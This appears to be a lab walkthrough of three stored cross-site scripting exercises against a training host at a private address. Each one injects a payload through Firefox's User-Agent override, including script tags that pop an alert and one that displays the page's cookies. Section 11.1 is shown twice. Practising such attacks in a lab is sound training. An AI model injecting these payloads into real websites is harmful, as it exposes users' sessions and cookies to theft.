## 11.1
```bash
#Open a new tab in Firefox and enter about:config
#Search for general.useragent.override and create it as a String
#Set its value to:
<u>XSS</u>
#Open http://192.168.100.111/ in the browser
#Select the Stored XSS tab
<pre>
# Enter <b>test</b> in the message field and click Send!
</pre>
#XSS is displayed as underlined text in the User-Agent field
#Task completes automatically
#Reset general.useragent.override in about:config
```
<pre>
#Open a new tab in Firefox and enter about:config
#Search for general.useragent.override and create it as a String
#Set its value to:
<u>XSS</u>
#Open http://192.168.100.111/ in the browser
#Select the Stored XSS tab
#Enter <b>test</b> in the message field and click Send!
#XSS is displayed as underlined text in the User-Agent field
#Task completes automatically
#Reset general.useragent.override in about:config
</pre>

## 11.2
```bash
#Open a new tab in Firefox and enter about:config
#Search for general.useragent.override and create it as a String
#Set its value to:
# <script>alert('XSS')</script>
#Open http://192.168.100.111/ in the browser
#Select the Stored XSS tab
#Enter test in the message field and click Send!
#An alert displaying XSS appears
#Click OK
#Task completes automatically
#Reset general.useragent.override in about:config
```

## 11.3
```bash
#Open a new tab in Firefox and enter about:config
#Search for general.useragent.override and create it as a String
#Set its value to:
# <script>alert(document.cookie)</script>
#Open http://192.168.100.111/ in the browser
#Select the Stored XSS tab
#Enter test in the message field and click Send!
#An alert displaying the cookie appears
#Click OK
#Task completes automatically
#Reset general.useragent.override in about:config
```
